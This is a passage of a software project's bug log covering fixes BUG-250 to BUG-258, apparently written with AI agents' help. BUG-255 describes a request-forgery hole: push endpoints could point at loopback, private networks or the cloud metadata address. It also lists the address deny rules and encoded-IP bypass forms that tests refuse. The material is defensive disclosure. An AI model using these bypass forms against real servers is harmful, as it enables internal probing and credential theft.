  - *Held by* `src/relay/handlers/federation_phase3_tests.rs` `a_pause_loses_nothing_and_repeats_nothing_and_a_flood_is_slowed_then_paused`, made deterministic the same day: the pause is held open until B has set aside every frame of it (it was three seconds of clock, which a busy machine once outran: "test setup: still inside the pause", 2026-11-01), then left to run out with a sixth line sent as it does; each line has its own millisecond. Seen red 2026-11-04 with the spawned forward as it was and 200 ms added before it (the race made certain): "not within 10s: B caught up after the pause". Green 20 runs in a row after the fix.

## BUG-250: a Files item's first file cannot be removed or replaced while editing it (FIXED 2026-11-06, found 2026-11-04)

**Reported by the operator** (2026-11-04, a screenshot of editing his Samsung_A16_5g item: the first .glb reads "the item itself. To take it away, remove the item." with only Rename, while the files added later have Remove): "I'm editing an upload but, I can't remove this GLB. I think it's cause it is the first item that the app uploaded. We need to be able to remove all files and add new ones (adding a new one worked but, I couldn't remove the old GLB.)"
- **The fix:** every file of an item can be removed, the first included, as long as one file stays. Removing the first makes the next one the item's main file (its preview and cover picked again); the last file left says why it cannot go (the item needs one: remove the item instead).
- **Where:** both apps (src/gui/pages/files/edit.rs and the website's edit form) and the relay route that removes an item's file, with tests through the real route, seen red first.
- **FIXED (2026-11-06): every file of an item can be removed, its main file included, while it keeps one; the next file then becomes the main one.**
  - *The relay* (`POST /api/files/item-files/remove`, storage `src/relay/storage/files_items.rs` `detach_media_file`): file 0 comes off when the item has another file. Its first added file becomes the item's own (`media_items.upload_filename`, with that file's kind and size), so its card, its preview and its page are chosen from it, and the item is one made for Media from then on (`from_shelf` 2: every added file was uploaded for Media). The old main file goes back to its chat or Shared files with its file kept when it came from there, as removing the item gives it back (the answer's `file_kept`); otherwise its row and its file go. The item's only file is refused with the words `ONLY_FILE` ("This is the item's only file, and an item needs one. To take it away, remove the item; to swap it for another, add the new file first, then remove this one."); the cover is not one of its files. W5 holds: file 0 must be named by its own stored name, and afterwards the item is named by its new own file.
  - *Both apps* (desktop `src/gui/pages/files/edit.rs` `draw_files`, `item_view.rs` `remove_question`; website `web/pages/files-edit.js`): the main file's row reads "name, main file, size" and has Remove while the item has another file; its question names the file that becomes the main one and says whether the old one is deleted or goes back where it was shared; the only file has no Remove, and a line under it says why. Words by key (`files.edit.*`).
  - *Following the new main file.* The edit form names the item by its new own file afterwards, so Save is not refused as out of date (desktop `take_item` takes the whole item into the form's `was`, which kept only the files and the cover before; website `save` and the visibility send read the page's current item). What showed the old file goes: desktop `take` starts the item's transfers afresh when its stored name changes (a video, a sound, a 3D view, downloads by file number); website `takeItem` drops its ticket, its members-only picture, a 3D view or a sound. A members-only picture is fetched afresh, not shown from before (desktop `tiles::cache_key`, website `blobFor`: both now include the item's stored name).
  - *Held by*, each seen red first: relay `every_file_comes_off_the_first_included_while_one_stays` (through the signed route; red with the old file-0 refusal put back: "file 0 by another file's name / left: (400, \"The first file is the item itself: remove the item instead.\") / right: (409, ...)") and `the_first_file_from_chat_goes_back_and_members_files_stay_put` (red with the `was_public` branch removed: "the chat file is given back / left: (Some(false), None) / right: (Some(true), Some(Public))"); desktop `the_main_file_comes_off_from_the_edit_form_on_the_real_relay` (the edit form against the relay's real routes on a loopback port; red with the main row's Remove taken out: "the main file's row has Remove", and with `take_item` as it was: "the form names the item by its new file / left: Some(\"1_phone.glb\") / right: Some(\"2_phone.stl\")"); website `scripts/tests/files-web-item.test.js` 18 (the relay's real answer and refusal from the shared fixture's new `remove_main`, made by `files_remove_core`; red with the main row's Remove taken out: "the main file's row has Remove", and with `save` naming the item by its file from when Edit opened: "Save names the item by its new main file (W5)" (actual '1764_p.glb')).
  - *A kept item (A7):* the keep covers the item's own file and the files on it when it was kept (`KEPT_FILES`, storage/files.rs: "A file added after the keep counts against its uploader's share until someone keeps the item again"). The own file counts as kept whatever it is, so promoting a file added after the keep would have turned bytes nobody kept into the server's and let a kept item's content be swapped for something no admin kept (found in review). So when the next file was added after the keep (`added_at > kept_at`), the keep ends (`kept_by` and `kept_at` cleared, as Stop keeping does) and the item's `kept` reads false in the answer, until an admin keeps it again; a file that was on the item when it was kept keeps the keep. Both apps' question for the main file of a kept item says so, as an if (they cannot see when a file was added): `files.edit.remove_main_kept_note`. Held by relay `a_kept_items_main_file_makes_way_only_for_a_file_the_keep_covers` (the promoted later file counts against the uploader's share, `media_bytes`; red with the check skipped: "the keep ends for a file added after it / left: Some(true) / right: Some(false)") and website `files-web-item.test.js` 19 (red with the note left off: "a kept item's question says the keep may end").

## BUG-251: the chat's 3D view of a model cuts off its Close the 3D view button at the bottom (FIXED 2026-11-06, found 2026-11-04)

**Reported by the operator** (2026-11-04, a screenshot of a .stl opened in 3D from a chat file card in v0.1548.0: the button's lower half is clipped by the panel's bottom edge, under the help line "drag to turn it, scroll to zoom ... 4,006 triangles."): "The close 3D view button at the bottom left of the file upload is pushed offscreen a bit."
- **The cause, to confirm:** the 3D canvas is sized to the space it was given before the help line and the button are laid out, so they spill past the panel's edge (src/gui/model_view/ and the chat card that opens it; grep "Close the 3D view").
- **The fix:** measure the help line and the button first and give the canvas what is left, so the button always sits inside the panel at every window size and Font Size (100% to 200%); a headless test that the button's rectangle lies inside the panel's, seen red first; the same check for the Files page's 3D view if it shares the code.
- **FIXED (2026-11-06): the line under the view and Close the 3D view are laid out first, and the view takes the height left, in the chat's 3D window and in the Files page's middle pane (they share the viewer).**
  - *The cause, confirmed:* the chat window (`chat/public_files.rs` `draw_model_window`) drew the view at 0.62 of its width (160 to 480 points), then the line, then the button, in a dialog whose body egui holds to the screen less its title bar only and cuts off past the screen's edge; on a screen under about 400 points tall (a 1024x640 window at 175%, or 1280x720 at 200%) the window ran past the screen and the button was cut. The Files page's middle pane guessed the line as two and a half lines of small text, so a long name, a narrow pane or a large Font Size pushed Close past the pane (at 2560x1440 and 200%, 13 points of it cut off).
  - *One viewer call:* `gui/model_view` `Viewer::show_fit(ui, theme, room, canvas_most, foot)`: the line is laid out at the view's width and the foot (the Close button) measured in a part of the page nobody sees, and the view gets the room they leave (at most `canvas_most`); a room too short for a view of `MIN_VIEW` (64 points) and the line keeps the view and Close and leaves the line out. The chat's window is `model_view::draw_window` (`public_files.rs` calls it): its body is held to `widgets::dialog::body_room`, the screen above the warning less the window's frame and title bar, worked out the way egui lays a window out. The middle pane fits the view to the part of the pane that can be seen; on a short window, where the three panes stack and each is only about 60 points tall, the view keeps Close and leaves the line out. Close gained a hint (`model_view.close_hint`); the line's words are a key now (`model_view.help`).
  - *Held by*, each seen red first: `gui::model_view::tests::the_chat_3d_window_keeps_its_close_button_inside_it_at_every_size` (the chat window as the app draws it, a long file name, screens 1024x640 to 2560x1440 at Font Size 100% to 200%: the window on the screen, Close inside the window and inside what of it can be seen; red with the old layout: "1024x640 at 175%: screen 585x366, window [[80.0 -6.5] - [505.2 372.2]], button [[87.0 337.0] - [237.0 365.2]]", and at 1024x640 at 200% and 1280x720 at 200%); `gui::pages::files::panes_tests::the_files_3d_view_keeps_its_close_button_inside_its_pane_at_every_size` (the Files page with a model's 3D view open, the same sizes; red with the old guess at 19 of the 20 (all but 2560x1440 at 100%), e.g. "2560x1440 at 200%: button [[369.7 697.1] - [524.2 725.6]], seen [[369.7 64.0] - [885.2 712.0]]", and "no Close the 3D view drawn" where it fell wholly off); `gui::widgets::dialog::tests::a_body_as_tall_as_body_room_keeps_the_whole_window_on_the_screen` (red with the room egui allows, the screen less the title bar alone: "the window stays on the screen (512x320): [[99.0 -3.5] - [413.0 323.5]]"). Snapshots `tests/snapshots/chat_model_window.png` (1280x720 at 175%) and `files_edit_one_file.png`.
  - *The website* puts Close the 3D view at the top of the view (`files-item.js`, `files-model-close` in the view's head) and has no 3D view in the chat, so it has no twin of the defect.

## BUG-252: public.guide restarts every 30 minutes, and its watchdog posts "Relay recovered" each time, because its backup script is a stale copy (FIXED in the repo 2026-11-06; public.guide puts itself right within about two hours of the next release; found 2026-11-05)

**Reported by the operator** (2026-11-04, a screenshot of #announcements full of "[Watchdog] Relay recovered and is responding again." every half hour since 2026-11-03 23:25): "Getting spam from the watchdog."
- **What happens (public.guide's journal, read 2026-11-05):** humanity-backup-db.timer runs (02:49:16); two seconds later the relay logs "continuous backup: the log was emptied by something other than the backup; starting a new generation"; three minutes on, /health's database read fails with "disk I/O error" (HTTP 503); the watchdog records a first failure, then restarts the relay on the second and posts the recovery. Every 30 minutes.
- **The cause:** public.guide's /usr/local/bin/humanity-backup-db is an OLD hand-installed copy (md5 8286827d...) that opens the database read-write, so the sqlite3 shell empties the WAL under the live relay when it closes. BUG-215 fixed the script in the repo (open read-only); united-humanity.us has the fixed copy (md5 46f8cdf0..., the repo's), and public.guide's release checkout has it too at /opt/Humanity/scripts/humanity-backup-db.sh, but relay-follow-releases updates /opt/Humanity, never /usr/local/bin.
- **The immediate fix (the operator, by hand, since the orchestrator may not write to the servers):** `ssh humanity-vps2 "sudo install -m 755 /opt/Humanity/scripts/humanity-backup-db.sh /usr/local/bin/humanity-backup-db"`.
- **The lasting fix (after the reset):** relay-follow-releases (and the main deploy) install the release's own copies of every script they run from /usr/local/bin, so a server can never keep a stale one; `just brief` (or the health dashboard) compares each server's installed scripts with the repo's and says when one differs; the watchdog's recovery post goes to the server's admins, not to #announcements, so a flapping server cannot fill a public channel.
- **FIXED 2026-11-06, what the code now does:**
  - **No installed copy can go stale.** `scripts/server-files.txt` lists every file a server runs from outside its checkout, with its role and mode: the backup script and `regen-releases-manifest` in /usr/local/bin, the units of the backup, the disk guard and the watchdog, and on a node that follows releases the follower and its units (`scripts/tests/server-files.test.js` fails if a unit in `scripts/systemd/` runs a path outside the checkout that is not listed). `scripts/install-server-files.sh` installs each line for the server's role from the checkout, beside the live file and renamed over it, says what it replaced (the old copy's md5 and date, the new md5), leaves alone a file the release does not carry, and reloads systemd when a unit changed. The deploy (united-humanity.us, every push) and `just sync` run it in place of their `cp -f` lines; `relay-follow-releases.sh` (public.guide) runs the release's installer after each update and on every hourly run that finds the node current, so a copy installed by hand is put right within the hour; a roll back installs nothing.
  - **`just brief` says when a copy differs.** Its SCRIPTS row (and `just server-files`, `scripts/check-server-files.js`) reads each server over one read-only ssh call and compares every installed copy with the repo's copy at the commit the server's checkout is on. On 2026-11-06 it read "united-humanity.us: all 8 installed files match" and "STALE: public.guide: ... /usr/local/bin/humanity-backup-db (8286827d; the repo's 46f8cdf0)".
  - **The watchdog's "recovered" notice goes to the admins only:** the journal and the alert channels they set up (Server Settings > ADMIN > Alert channels, the route its down alert already took), in the same plain words, never a chat channel (`scripts/tests/watchdog-target.test.js` runs it through three outages and fails on any chat post).
  - **The follower's own pre-update database backup opens the live database read-only**, as the backup script does since BUG-215 (it was the same read-write `sqlite3 .backup`, run while the old relay was still on the database).
  - **Found beside it, also fixed:** united-humanity.us kept 29 GB of build leftovers in /opt/Humanity/target/release (deps/, build/, incremental/, .fingerprint/) from when it compiled on the server, and public.guide its own, because they were cleared only at 80% (deploy) or 88% (disk guard) disk. `scripts/clear-build-cache.sh` now deletes everything in target/ around the relay's program and the deploy's markers (`HumanityOS`, `.source`, `.started`, `.incoming`), and the deploy runs it on every push, the disk guard every 20 minutes (`scripts/tests/build-leftovers.test.js`).
- **By itself, and by hand:** nothing has to be run by hand. public.guide's follower today (installed 2026-10-11) updates to the first release that carries this, and as before installs that release's copy of itself; the next hourly run is the new follower, which finds the node current, runs the installer and replaces /usr/local/bin/humanity-backup-db, saying so in `journalctl -u humanity-relay-follow`. The restarts stop then, within about two hours of that release, and its disk guard clears its build leftovers. To stop them before that release, the one line above, once. united-humanity.us's installed files already match; its next push clears the 29 GB. Neither server has an alert channel set up yet (no `data/alert-channels.secrets.json` on either, read 2026-11-06), so until one is added in Server Settings > ADMIN > Alert channels a recovery notice reaches only the journal.

## BUG-253: the game's notices pop up on the character picker before the world is entered (FIXED 2026-11-06, found 2026-11-05)

**Reported by the operator** (2026-11-05, a screenshot of v0.1548.0's Who / Where picker, "Enter as Shaostoul -> My Homestead (solo)" not yet pressed, with four garden toasts stacked bottom centre: "The sunflower plants in oilbed 8 are flowering, and indoors nothing carries their pollen..."): "I hadn't entered the world yet. I clicked to view characters. Then the game seems to have launched as per the bottom middle popups."
- **To find:** whether the home's simulation runs (and announces) while the picker is open, before Enter: the farm clock bringing the garden up to now (docs/design/farm-clock.md, offline progression) and its pollination notices drawn as toasts over the picker. Either the world is being loaded and ticked before the person chose to enter, or its catch-up notices are raised as toasts wherever the person is.
- **The fix:** nothing of a world runs or speaks before Enter; a catch-up's notices wait for the world (or go to the notices list, not toasts), so the picker shows only the picker. A test: open the picker with a home whose garden would announce, and no toast is raised until Enter; seen red first.
- **What happened (found 2026-11-06): the world ran and spoke from startup.** The home's save is put on the world at startup (the pages show the character's things), Play loads the 3D world behind the picker (its stage), and the picker loads the character it preselects onto that world with the offline catch-up (engine/save_slot.rs `apply_pending_load`). The world's systems ticked by the frame's time every frame from startup, whatever page was open (lib.rs), and everything they said (the systems' `player_notices`, the catch-up's "While you were away") went straight to the toasts, whatever was on screen. The flowering notice is told once per bed while it flowers, on the first farm step that sees the bed in flower; which step it was for the operator (a bed arriving with the 3D world Play loads, or the picker's load of the preselected character) was not reproduced in the running game. Every path from startup to Enter could raise it, and now none can show it before Enter.
- **FIXED (2026-11-06): nothing of a world runs or speaks before Enter** (gui/world_entry.rs, engine/world_hold.rs). The world runs once the person has stood in it this session, and not while the picker (or its Edit look) is open; held, its systems still take what a page asks of them (an Inventory page transfer) but no time passes for them. What the world says while held waits (`GuiState::held_world_notices`) and is shown on the frame the person enters; a save loaded while held drops what the world before it said, and the farm tells the loaded world's beds again (its told-once sets cleared on a load). No time is lost: a save written while the world is held is stamped with the moment the world is current to (save_load.rs `WorldHold`), so the next load's catch-up counts the held time. After entering, a page over the world leaves it running, as before.
  - *Held by* `src/engine/world_hold_tests.rs` (`the_picker_open_over_a_home_whose_garden_would_announce_raises_no_toast_until_enter`: a dashboard, then the picker and its Edit look over a home with a tomato flowering indoors, no toast and no growth; Enter shows the notice once and the garden's time runs; and `a_load_while_held_drops_the_old_worlds_notices_and_its_own_waits`), `save_load::tests::a_held_world_is_saved_as_current_to_when_it_was_held` and pollination's `a_loaded_world_is_told_its_flowering_beds_again`, each seen red first; and `just verify-runtime`.

## BUG-254: the Performance page's donut charts other than GPU frame time draw their values in the wrong column, and their slices do not match their rows (FIXED 2026-11-06, found 2026-11-05)

**Reported by the operator** (2026-11-05, a screenshot of Dev > Performance at his 2560x1440 in v0.1548.0): "in the performance page the circles and the pie cuts don't seem to be angled properly. GPU frame time looks good but all the others look broke."
- **What the screenshot shows:** the page is two columns of charts (GPU frame time and Graphics memory on the left, CPU frame time and System memory on the right). The percentages and amounts that belong to a LEFT chart's legend rows are drawn far right, beside the RIGHT chart's legend (13 values beside the CPU rows, which match the GPU legend's 13 rows; 8 values beside System memory, which match Graphics memory's 8 rows), so each right chart reads as if its rows had the wrong numbers, and the right charts' slices (CPU, System memory) and Graphics memory's do not agree with the rows shown next to them.
- **The fix:** each legend's values are laid out inside its own chart's column (a right-aligned value measured against the column, not the window), and each donut's slices are drawn from the same rows its legend lists, in order; a headless test at 2560x1440 and 1280x720 that every value sits inside its own chart's column and each slice's angle equals its row's share, seen red first; snapshots of the page.
- **What it was (measured 2026-11-06 on the real Dev > Performance path at 2560x1440):** every number was inside its own pie's column, but right-aligned against the whole column. The GPU row "World surface (locked)" at x 32..157 had its "50%" and "6.90 ms" at x 1202..1275: a thousand points from its own name and 22 from the CPU pie's first name at 1297, so every left pie's numbers read as the right pie's rows, and the right pies then seemed to disagree with their own wedges. And the CPU pie's neighbouring rows "Maps: where you are", "Maps: symbols", "Maps: plan tiles" and "In-world screens" shared one colour (nav_tools), as did "Game systems" and "Data for the open pages" (accent), so their wedges ran together into one. The wedges' angles were right.
- **FIXED (2026-11-06):** the legend is a table as wide as its words (the widest share, amount and name, measured first), each row reading swatch, share, amount, name, so every number stands next to its own name whatever the names' lengths (with the names first, one long name pushed the short names' numbers nearer the next pie's names: measured at 1280x720), beside the donut when the column has room and under it when not; the page uses two columns only when every pie fits beside its legend (src/gui/widgets/pie.rs); a thin cut in the hole's colour separates neighbouring wedges; a legend row under the pointer lifts its wedge and names it in the middle; the footer wraps under its own pie; and neighbouring rows of a pie look different over the page (data/performance/budget_systems.ron): measured as the eye sees them, since info, nav_tools and badge_verified are one blue, accent and nav_dev one orange, and the orbit_line and constellation_line tokens that coloured three wedges (Orbit + guide lines, Star field, the VRAM Particles) are drawn at a tenth and barely showed on the black page. The pie's words come from data/i18n/en.json (`performance.pie_*`).
  - *Held by* `src/gui/pages/performance_layout_tests.rs` (`every_number_beside_its_own_name_and_every_wedge_its_rows_share`, at 2560x1440 and 1280x720: each number inside its own column and nearer its own name than any other pie's, the legend no wider than its words, every wedge its row's share in order and colour, no two neighbours alike) and `performance::tests::neighbouring_rows_differ_in_colour`, each seen red first; the snapshots `performance`, `performance_wide` (2560x1440) and `performance_narrow`.

## BUG-255: a Web Push subscription could point the server at itself or its own network, its signature did not cover the endpoint, and anyone could remove one; the unused link preview fetcher had the same request-forgery hole (FIXED 2026-11-06, found 2026-11-06)

**Found by the security-cadence agent** (2026-11-06, the operator's SOP checkup that also cleared the three `cargo audit` vulnerabilities): three parts, each confirmed by reading the code before it was fixed. A fourth, the link preview fetcher, was found the same day by another agent and added to this fix by the orchestrator.
- **Server-side request forgery.** `POST /api/push/subscribe` kept ANY endpoint URL, and the relay POSTs to every subscription of a person whenever they get a DM, a mention or a task notice while offline (`push_send.rs`). Anyone signed in could have the server send requests to itself (`http://127.0.0.1:<port>/`), into the network it sits on (10.x, 192.168.x), or to a cloud's metadata service (169.254.169.254), and whether a 404 or 410 then made the relay forget the subscription was a small signal back about what answered there (a port probe).
- **The signature did not cover the endpoint.** It was Dilithium3 over `push_subscribe\n{timestamp}` only, so a signed request seen once could be sent again within its five minutes with another endpoint; a timestamp from the future was never refused (`now.saturating_sub(ts)` is 0), so such a request never went stale; and there was no replay memory.
- **Unsubscribe had no authentication.** `POST /api/push/unsubscribe {endpoint}` removed the row for whoever asked (low risk: an endpoint is hard to guess, but anyone holding one could remove it).
- **The link preview fetcher** (`handlers/utils.rs` `fetch_link_preview`, not called anywhere yet; chat-access rung 3 plans to switch it on) was the same class: it looked a link's name up once, then let its own client look it up again at connect time (so the address checked was not the one used) and follow three redirects unchecked (a redirect to http://127.0.0.1 skipped the check entirely), counted only IPv6 loopback and unspecified as private (so `http://[::ffff:127.0.0.1]/`, `fc00::/7` and `fe80::/10` passed), and fetched anyway when the name did not resolve. It also read the whole page before refusing one over 256 KB, and cut a long description by bytes, which panics on a multi-byte character.
- **FIXED (2026-11-06):**
  - *One shared guard for every request to an address someone else handed the server* (`src/relay/outbound.rs`, `OutboundGuard` on `RelayState::outbound`; its doc comment names it as the one place, for anything new as well, the planned "Where does this go?" link check included): a web address (https only for Web Push, http or https for a web page) of at most 2,048 characters, printable ASCII, no name or password in it, whose host is a NAME (never an IP address, however written: `https://2130706433/`, `0x7f.1` and `127.0.0.1.` are 127.0.0.1 too), not `localhost`, and every address that name has public (`is_public`: loopback, private, link-local, unique-local, CGNAT, multicast, unspecified, documentation, benchmarking and reserved refused, IPv4 and IPv6, an IPv4 address carried in an IPv6 one, mapped, NAT64 or 6to4, judged as that IPv4 address; a name with one public and one private address is refused whole; a name that does not resolve is refused). Deliberately NOT a list of known push services, so a self-hosted UnifiedPush/ntfy/autopush keeps working while it is public.
  - *The address checked is the address used*: the shape is checked before every request and every redirect (an IP-address host never reaches a resolver: hyper-util connects to it directly), and a name is looked up only by the guarded client's own reqwest resolver (`PublicOnly`), which hands the connector the addresses only when every one is public, so checking and connecting are one step with no second lookup for a rebinding name to race. The guarded clients follow no redirect by themselves and use no proxy (a proxy looks the name up itself); `OutboundGuard::get` follows redirects itself, each hop checked the same way, at most the number it is given (3 for a link preview), and reports a refusal found anywhere in a failed request's causes (`refusal_in`). Web Push is checked at subscribe (shape, then, only for a signed request, the name looked up) and again at every send; a row that fails at send is skipped and logged without its endpoint, never deleted (a fault in the rule must not silently forget subscriptions whose browsers think they are still subscribed).
  - *Signed over what is kept* (`src/relay/push_routes.rs`, the routes moved out of api.rs): subscribe `{key, endpoint, p256dh, auth, timestamp, sig}` signs `push_subscribe\n{endpoint}\n{p256dh}\n{auth}\n{timestamp}`; unsubscribe `{key, endpoint, timestamp, sig}` signs `push_unsubscribe\n{endpoint}\n{timestamp}` and removes only the signer's own row (another person's endpoint or an unknown one both answer 404); both at most 5 minutes old and 30 seconds ahead, used once (`auth_nonce_fresh`, keyed by the route's short tag so a long endpoint never sits in the replay memory). The browser's keys must be a P-256 point and a 16-byte secret. The words are pinned in `scripts/tests/fixtures/push-signing-v1.json`; docs/reference/cryptography.md's Web Push row says the same. No old shape kept; existing rows stay valid.
  - *Both apps*: the website's chat signs the new subscribe (`web/chat/chat-ui.js` `subscribeToPush`, through `pqSignChatMessage`) and Settings the new unsubscribe (`web/pages/settings-app.js` `unsubscribeFromPush`, through `getPqSignedAuth`; with no identity readable on that page nothing is sent, and the server forgets the row on the push service's 410). A refusal answers `{reason, error}`; the chat tells the person in plain words by key (`notifications.push_refused_*`: the notification service must be on the public internet over a secure connection, the device's clock looks wrong, and so on) and the chat now sends the browser's current subscription again, signed, once on every page load (`requestNotifications`, not on each reconnect), instead of once ever behind a `hos_push_subscribed` mark: the server forgets a subscription on a 404 or 410 from the push service (and refuses one its guard rejects), and a browser holding the mark never subscribed again (found by a critic the same day). A subscription the browser made under an older key of the server is dropped and made anew; push turned off in Settings (`hos_notify_enabled` false) stays off. The desktop app has no Web Push subscription.
  - *The link preview fetcher* now goes through the same guard (`OutboundGuard::get`, http or https, three redirects each checked), reads at most 256 KB a piece at a time, and cuts a description on a character boundary.
  - *The test seam*: tests reach their stand-in services (plain http on 127.0.0.1) through `OutboundGuard::allowing_test_service(port)`, which lets exactly that address through, and fixed resolver answers come from `OutboundGuard::with_names`; both, with the field and the enum variant they set, are `#[cfg(test)]`, so no release build, no relay build, and no setting or environment variable can turn them on.
  - *Held by*, each seen red first. `relay::outbound::tests`: `only_public_addresses_count_as_public`, `url_shapes_the_server_does_not_send_to`, `the_guarded_clients_resolver_hands_over_only_public_addresses`, `a_refused_endpoint_in_the_database_is_never_connected_to` (eight refused push rows pointing at a 127.0.0.1 tripwire: nothing connects, and the seam's one push does), `the_test_seam_lets_through_one_address_only`, `redirects_are_followed_only_to_addresses_checked_hop_by_hop`. `relay::push_routes::tests`: `a_subscribe_to_a_private_or_plain_address_is_refused` (loopback, 10.x, 192.168.x, 169.254.x, ::1, fc00::, ::ffff:127.0.0.1, http, localhost, userinfo, too long), `a_name_that_leads_to_a_private_address_is_refused`, `a_signature_over_another_endpoint_is_refused` (with a future timestamp and a replay), `unsubscribe_needs_the_owners_signature`, `the_signed_words_are_the_fixtures`. `relay::handlers::utils::link_preview_tests`: a page read through a checked redirect, `a_link_preview_follows_no_redirect_to_loopback`, `a_link_preview_of_a_name_that_leads_to_10_x_is_refused`, `a_link_preview_of_an_unresolvable_name_is_refused`, `a_long_description_is_cut_on_a_character_boundary`. The push gates: all 10 red in one run with the guard taken out, the endpoint left out of the words signed and unsubscribe as it was ("https://127.0.0.1/wpush was kept: (200, {"status":"subscribed"})", "the relay connected to 127.0.0.1 4 time(s)", "an unsigned unsubscribe was accepted"). The redirect and link preview gates (the old fetcher has no seam to drive, so against the new code with one protection out at a time): `get` following each Location unchecked ("a redirect to http://127.0.0.1:<port>/x connected: 1 hit(s)"), the resolver unchecked ("a redirect to http://loopback.example.com:<port>/x connected: 1 hit(s)", and the 10.x name went on to be tried), and a failed lookup let through ("refused as unknown, got Err(Failed(...))"). `scripts/tests/push-subscribe-web.test.js` (in `just rig-tests`) runs the real website code over a stand-in browser and holds the bytes it signs to the fixture, and checks that a forgotten subscription is sent again on the next load: 5 of 5 red against the files as they were ("the bytes signed are the fixture's subscribe preimage", actual `push_subscribe\n1800000000000`; "a forgotten subscription is re-sent on the next load", 0 sent). The web_push end-to-end tests went red with the guard in ("the push service heard nothing") and green through the seam.

## BUG-256: a chat file outlives its message when the message leaves by the retention sweep or a channel clear (FIXED 2026-11-06, found 2026-11-06)

**Found by** the poster-picture rung's walk over every road a chat video leaves by (docs/design/media-player.md, "Rung 2: the poster picture"). Deleting a message now deletes the chat files only it linked, with their poster pictures (`src/relay/handlers/federation_log.rs` `delete_own_message_in` and `delete_message_by_id_in`, over `Storage::delete_files_of_deleted_message_in`): before that rung a deleted message's video stayed at its address until its author's keep-N limit pushed it out. Two roads still take the message and leave its file behind, publicly reachable by anyone who kept the address, until the keep-N limit does:
- the message retention sweep (`src/relay/storage/channels.rs` `expire_messages`, Server Settings' `message_retention_days`), and
- an admin's channel clear (the same file's `DELETE FROM messages` for one channel, and for every channel).
- **The fix:** read the departing messages' (author, words) before each delete, then run `Storage::delete_files_of_deleted_message_in` for them (the names a message links, `storage/uploads.rs` `upload_names_in`; the author's own chat-shelf files that no remaining message links). For a large sweep, gather the candidate names first and look for their links in one pass over the remaining messages instead of one search per file. A test each: a video posted, the retention lowered so its message expires (or its channel cleared), the sweep run, the video and its poster picture gone and a file another message still links kept; seen red first.
- **Fixed 2026-11-06** as written above. The retention sweep (`expire_messages_in`, called by the expiry pass with its folders) and both admin clears (`wipe_channel_messages_in` for one channel, `wipe_messages_in` for every channel, from the chat's `/wipe` and `/wipe-all`) read the departing messages' (author, words) in the same locked step as their delete, then hand them to `Storage::delete_files_of_deleted_messages_in` (`src/relay/storage/uploads.rs`), the batch twin of the one-message delete: the candidate names are gathered first, the remaining messages that link any upload are read in ONE pass (a link to a name, or to anything whose name starts with it, keeps it: the one-message rule), and each file left costs one keyed delete of its author's own chat-shelf row, the file and its poster picture going from disk with it. Test: `the_retention_sweep_and_a_channel_clear_take_the_files_their_messages_posted` (`src/relay/poster_tests.rs`), seen red with the file step taken out of the sweep ("the sweep took the video only the expired message linked, and its picture", left (true, true)) and, separately, out of the channel clear ("the clear took Bob's video and its picture", left (true, true)).
- **The migration review (2026-11-06) found**: a System message (an admin's /lockdown) is stored with `from_key` NULL, and the first version read it as text, so one such row made the sweep and both clears fail for ever. They now read both columns as optional, gather only the messages that link an upload at all (`instr(content, '/uploads/') > 0`, so a full clear does not load every message under the writer lock), and return the DELETE's own count. Test `expiry_and_wipes_survive_a_message_with_no_author` (`storage/channels.rs`), red against the first version (the sweep returned Err on the System row).

## BUG-257: the game's sound effects kept their decoded files for the whole run whatever the Dev page's "turn off all reuse" switch said (FIXED 2026-11-06, found 2026-11-06)

**Found by the loudness agent** (2026-11-06, building "Even out loudness" in `crates/humanity-core/src/audio/mod.rs`): `AudioManager::load_sound` kept every sound file it decoded, by path, for the whole run (`sound_cache`), and never asked `humanity_core::reuse::enabled()`. CLAUDE.md's reuse rule (2026-10-30): every reuse obeys the one switch, and "A new reuse that does not ask is a bug". With the switch off a sound file changed on disk still played its old decoded copy until a restart, exactly the stale-data symptom the switch exists to rule in or out.
- **FIXED (2026-11-06):** with reuse off the kept copies are dropped and every play decodes its file again; the new per-file loudness measurements (`measured_cache`) obey the same switch, and the measured loudness table is not trusted with it off (each sound is measured on the spot). *Held by* `audio::levels::tests::shipped::with_reuse_off_a_sound_is_measured_not_looked_up` (seen red with the switch ignored: "reuse off: measured on the spot") and the device test `audio::kira_edge_tests::even_out_loudness_reaches_a_one_shots_volume_on_a_device` (reuse off: within 0.01 dB of the table). The design: docs/design/loudness.md, "The reuse switch".

## BUG-258: the seams of the 2026-11-06 merges: a wall screen's chat video strands its row in Full window and plays silent; Full window cuts Close off a short screen; a click on a page before Enter gets no answer (FIXED 2026-11-06, found 2026-11-06)

**Found by a critic's review of the day's merges** (2026-11-06, at commit f6631f02b), each finding checked in the code before it was fixed.
- **A wall screen's Full window stranded the video (confirmed).** The console room's `desk_monitor_2` shows `page:chat` (data/machines/home.ron); the chat drawn there uses the screen's own set of videos (gui/screen_surface.rs `ScreenTextures`), whose only per-frame call was `end_frame`, while `draw_video_window`, the only thing that draws the window and closes it, runs for the app screen's set alone (lib.rs). Pressing Full window on the wall set `window`: the row then said "Playing in its own window." and stopped before its controls, was never polled, was exempt from the off-screen drop, its finished fetch was never read (so the view never learned its temporary copy and could not delete it), and chat.rs took `window_open()` as a modal, shutting that screen's reaction popups for good.
- **A wall screen's videos were always silent (confirmed),** their Mute and volume doing nothing: the engine handed only the app screen's set to the mixer (lib.rs `sync_video_sound`).
- **Full window cut Close off a short screen (confirmed by its test).** The picture was sized to 0.72 of the screen's height, with the seek bar, the buttons and Close under it, and no `widgets::dialog::body_room` (BUG-251's fix). With a video whose words run under its picture, 10 of the 20 window sizes and Font Sizes tested lost Close: every screen under about 620 points tall (1024x640 and 1280x720 at 125% to 200%, 1920x1080 at 175% and 200%); at 1280x720 at 200% the window ran past the screen's top and bottom and Close was not on the screen at all.
- **A click on a page before Enter got no answer (confirmed by its test).** BUG-253 held everything the systems said until Enter, and a system's reply to the person's own press (a craft at an unpowered station, "needs 2 more Iron Ingot", a Plant press with no seed) went the same way: on the picker the press did nothing visible.
- **FIXED (2026-11-06):**
